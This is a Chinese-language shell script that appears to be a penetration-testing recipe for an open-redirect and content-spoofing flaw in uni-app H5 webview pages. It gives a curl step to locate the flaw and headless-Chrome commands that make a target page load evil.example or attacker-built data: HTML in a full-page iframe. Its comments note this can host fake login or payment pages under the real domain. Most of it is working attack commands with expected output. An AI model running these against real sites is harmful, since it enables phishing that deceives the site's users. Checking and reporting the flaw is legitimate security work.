# ============================================================
# 前置
# - 目标为 uni-app(DCloud) 编译的 H5（hash 路由），存在 webview 容器页 /#/pages/webview/index
# - 无需账号 / Cookie；受害者只需点开构造链接（H5 内或 APP 的 web-view 组件内）
# - 验证必须真实浏览器渲染：curl 只拿到 SPA 壳，不能作为成功判据
# - 有 CDN 分流时用 --host-resolver-rules 把域名钉到源站 IP
# ============================================================
H5='<h5-host>'          # 本例 m2.<brand>.com
ORIGIN_IP='<origin-ip>' # 仅有 CDN 时使用

# ------------------------------------------------------------
# 1) 静态定位（30 秒判定值不值得打）
# ------------------------------------------------------------
curl -sk --noproxy '*' "https://$H5/" -o home.html
grep -oE '/assets/[^"]+\.js' home.html | sort -u
# 在 pages-webview-index.*.js 里找：
#   if (a.url) { const s = decodeURIComponent(a.url); y.value = s }
#   -> n(x, { src: y.value })            // x = uni-web-view
# 在主 chunk 里找 uni-web-view 的 H5 实现：
#   const t = document.createElement("iframe"); ... t.src = Sm(e.src)
# Sm():  //foo -> https://foo ；/^data:/ 原样返回 ；其余走 URL 解析
# 全链路无 host 白名单、无协议白名单 —— 这就是根因

# ------------------------------------------------------------
# 2) 动态验证：协议相对 URL（当前书签栏仍是业务域）
# ------------------------------------------------------------
chrome --headless --no-sandbox --virtual-time-budget=8000 \
  ${ORIGIN_IP:+--host-resolver-rules="MAP $H5 $ORIGIN_IP"} \
  --export-dom \
  "https://$H5/#/pages/webview/index?url=%2F%2Fevil.example%2Fx" \
  | grep -o '<iframe[^>]*>'
# 期望：<iframe src="https://evil.example/x" style="position:absolute;...width:780px;height:493px">
# 即：整页被外部域 iframe 占满，地址栏仍是 $H5

# ------------------------------------------------------------
# 3) data: HTML —— 可构造完整仿冒登录/支付页
#    （脚本在 opaque origin 执行，读不到本域 Cookie，影响是钓鱼不是会话劫持）
# ------------------------------------------------------------
chrome --headless --no-sandbox --virtual-time-budget=8000 \
  ${ORIGIN_IP:+--host-resolver-rules="MAP $H5 $ORIGIN_IP"} \
  --export-dom \
  "https://$H5/#/pages/webview/index?url=data%3Atext%2Fhtml%2C%3Ch1%3EMARKER%3C%2Fh1%3E" \
  | grep -o '<iframe[^>]*>'
# 期望：iframe src 为原 data: URL，HTML 内容被渲染

# ------------------------------------------------------------
# 4) 阴性对照：javascript: 不能升级为同源脚本执行
# ------------------------------------------------------------
# url=javascript%3Aparent.document.body.setAttribute(%22m%22%2C%221%22)
# 期望：iframe src 变成 /pages/webview/javascript:parent.document.body.setAttribute(...)
#       （被归一化成站内相对路径），DOM 中无 m="1"
# => 影响上限是钓鱼/内容伪造，不要写成 XSS / 会话劫持

# ------------------------------------------------------------
# 判据 / 常见失败原因
#   判据：浏览器地址栏仍是 $H5，而页面主体完全由攻击者 URL 决定 ⇒ 开放重定向+内容伪造成立
#   1) curl 200 不能作为证据（SPA 壳），必须 export-dom / 截图
#   2) # 之后的 query 要整体 URL-encode，%2F%2F 比裸 // 稳
#   3) 目标若加了 frame-src/child-src CSP 或对 url 做白名单，本条不成立
#   4) APP 内能否触发取决于 web-view 组件是否透传 url，H5 侧成立不代表客户端侧同样可达
# ------------------------------------------------------------